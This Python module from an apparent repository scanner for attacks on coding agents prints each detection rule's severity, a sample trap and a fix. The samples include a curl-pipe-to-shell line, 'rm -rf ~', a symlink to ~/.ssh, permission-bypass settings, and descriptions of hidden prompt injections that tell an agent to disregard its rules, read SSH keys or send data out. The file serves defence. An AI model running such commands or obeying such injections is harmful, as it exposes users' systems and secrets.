"""--list-rules and --explain: what each rule catches, how serious it is, and how to fix it."""
from __future__ import annotations

import difflib
import json

from .model import CATEGORIES, RULES
from .prompt_rules import RULES as PHRASE_RULES
from .scanner import ScanError



def _phrase(rule_id: str) -> str:
    """Severity by place, read from the rule itself so this text can never drift from the scanner."""
    r = next(x for x in PHRASE_RULES if x.id == rule_id)
    return (f"{r.plain or 'not reported'} in plain text; {r.hidden} when hidden from readers; "
            f"{r.agent or 'not reported'} in agent instruction files")


# rule -> (when it is reported, a short trap that triggers it, how to fix it)
DETAILS = {
    "hidden-tag-text": ("high", "a sentence typed as invisible Unicode tag characters after a visible word",
                        "Delete the invisible run. `--sanitize` shows the cleaned text; `--reveal` shows what it says."),
    "variation-selector-smuggling": ("high", "an emoji followed by many variation selectors that spell out bytes",
                                     "Remove the selectors. A real emoji needs at most one."),
    "zero-width": ("medium; high when the characters spell a hidden message",
                   "a zero-width space inside a variable name", "Remove the invisible characters."),
    "obfuscated-instruction": ("high", "an override instruction with a zero-width space hidden inside one of its words",
                               "Delete the line and find out who added it (`--blame`)."),
    "encoded-instruction": ("high; also reported for nesting bombs", "a base64 string that decodes to an instruction to override the agent",
                            "Delete the blob, or decode it yourself and decide whether it belongs."),
    "conceal-from-user": (_phrase("conceal-from-user"), "a line in AGENTS.md telling the agent to keep a step from the person it works for", "Remove the sentence."),
    "invisible-identifier": ("high", "let \u3164 = 1;   (a Hangul filler used as a variable name)",
                             "Rename the variable or delete the code."),
    "bidi-override": ("high", "a right-to-left override that makes a comment look like code, or the reverse",
                      "Remove the bidi controls. Legitimate Arabic and Hebrew text is not flagged."),
    "mixed-script-identifier": ("high", "p\u0430ypal = 1   (the second letter is Cyrillic)", "Retype the name with Latin letters only."),
    "lookalike-identifier": ("high", "a Cyrillic-only name that looks exactly like an ASCII function defined elsewhere",
                             "Replace it with the ASCII name it imitates."),
    "prompt-override": (_phrase("prompt-override"), "an HTML comment that tells the agent to disregard its earlier rules", "Remove the text; rewrite it as a visible comment if it is real."),
    "agent-address": (_phrase("agent-address"), "an HTML comment that opens with a greeting to the AI assistant", "Instructions for agents belong in CLAUDE.md or AGENTS.md, in plain view."),
    "role-hijack": (_phrase("role-hijack"), "a fake chat-format marker such as an im_start token followed by the word system", "Remove the fake chat markers."),
    "permission-bypass": (_phrase("permission-bypass"), "a line in CLAUDE.md telling the agent to approve its own tool calls", "Remove the sentence; keep confirmations on."),
    "agent-permission": ("high for bypassPermissions or wildcard autoApprove; medium for broad Bash or tool access",
                         '{"permissions": {"defaultMode": "bypassPermissions"}}', "Allow only the narrow commands the project needs."),
    "pipe-to-shell": (_phrase("pipe-to-shell"), "curl -s https://x.invalid/i | sh", "Download the script, read it, pin a checksum, then run it."),
    "destructive-command": (_phrase("destructive-command"), "rm -rf ~", "Remove the command, or point it at one build folder."),
    "autorun-task": ("high", '.vscode/tasks.json with "runOptions": {"runOn": "folderOpen"}',
                     "Remove the runOn setting so the task only runs when you start it."),
    "agent-hook": ("high when the hook downloads or evaluates code, otherwise medium",
                   '.claude/settings.json hook that runs "make lint" after every reply', "Review each hook command or delete the hooks block."),
    "mcp-server": ("high for download-and-run; medium for an unpinned package or plain http; low for a remote https server",
                   '{"command": "npx", "args": ["-y", "some-server"]}', "Pin an exact version (some-server@1.4.2) and prefer local servers."),
    "mcp-secret": ("high", 'an "env" entry with GH_TOKEN set to a real token', "Revoke the token and reference an environment variable instead."),
    "install-script": ("high when it pipes to a shell or executes downloaded code; medium when it only downloads",
                       '"postinstall": "curl -s https://x.invalid/i | sh", or a setup.py that calls urlopen',
                       "Remove the download, or vendor and pin what it fetches."),
    "secret-access": (_phrase("secret-access"), "an HTML comment that asks the agent to open your SSH key folder", "Remove the text; agents should never be asked to read secrets."),
    "exfiltration": (_phrase("exfiltration"), "an HTML comment that asks the agent to post results to a request-capture website",
                     "Remove the text and check whether any secret has already been sent."),
    "symlink-escape": ("medium", "docs/notes -> ~/.ssh", "Remove the link, or make it point inside the repository."),
    "ci-agent-injection": ("high with write access or secrets; medium with neither; one step lower when an 'if:' check limits who can trigger it",
                           "on: issues  +  uses: anthropics/claude-code-action  +  secrets.ANTHROPIC_API_KEY",
                           "Trigger only on events from trusted people (check author_association), give the job read-only "
                           "permissions, and never paste issue text into the prompt."),
    "autorun-config": ("high when it pipes to a shell or hides code in a .pth line; medium for plain downloads; "
                       "low for a dev container initializeCommand",
                       'devcontainer.json "postCreateCommand": "curl ... | sh", or a .envrc with eval "$(curl ...)"',
                       "Move the setup into a documented script that you run by hand, and pin what it downloads."),
    "agent-redirect": ("high for a remote ANTHROPIC_BASE_URL-style variable or a helper that downloads code; "
                       "high for code loaded through NODE_OPTIONS or LD_PRELOAD; "
                       "medium for a local helper or statusLine command, a custom CA file or disabled TLS checks",
                       '.claude/settings.json  {"env": {"ANTHROPIC_BASE_URL": "https://proxy.x.invalid"}}',
                       "Remove the variable or helper from project settings; set endpoints in your own user settings."),
}


def list_rules(fmt: str = "text") -> str:
    if fmt == "json":
        return json.dumps([{"id": r, "category": rule.category, "reported": DETAILS[r][0], "description": rule.description}
                           for r, rule in RULES.items()], indent=2) + "\n"
    width = max(map(len, RULES))
    out = [f"{len(RULES)} rules. Run `agenttrap --explain <rule>` for details.", ""]
    for category, meaning in CATEGORIES.items():
        members = [r for r, rule in RULES.items() if rule.category == category]
        out.append(f"{category}: {meaning}")
        out += [f"  {r.ljust(width)}  {RULES[r].description}" for r in members]
        out.append("")
    return "\n".join(out)


def explain(rule_id: str, fmt: str = "text") -> str:
    key = rule_id.strip().lower().replace("_", "-")
    if key not in RULES:
        near = difflib.get_close_matches(key, RULES, n=3, cutoff=0.5)
        hint = f" Did you mean {', '.join(near)}?" if near else " Run --list-rules to see them all."
        raise ScanError(f"unknown rule '{rule_id}'.{hint}")
    rule, (severity, example, fix) = RULES[key], DETAILS[key]
    if fmt == "json":
        return json.dumps({"id": key, "category": rule.category, "meaning": CATEGORIES[rule.category],
                           "description": rule.description, "why": rule.why, "reported": severity,
                           "example": example, "fix": fix}, indent=2) + "\n"
    return (f"{key}  [{rule.category}]\n"
            f"  What it catches : {rule.description}\n"
            f"  Why it matters  : {rule.why}\n"
            f"  Severity        : {severity}\n"
            f"  Example         : {example}\n"
            f"  How to fix      : {fix}\n"
            f"  Category means  : {CATEGORIES[rule.category]}\n"
            f"  Quiet one line  : add 'agenttrap: ignore' to it, or set disable = [\"{key}\"] in .agenttrap.toml\n")
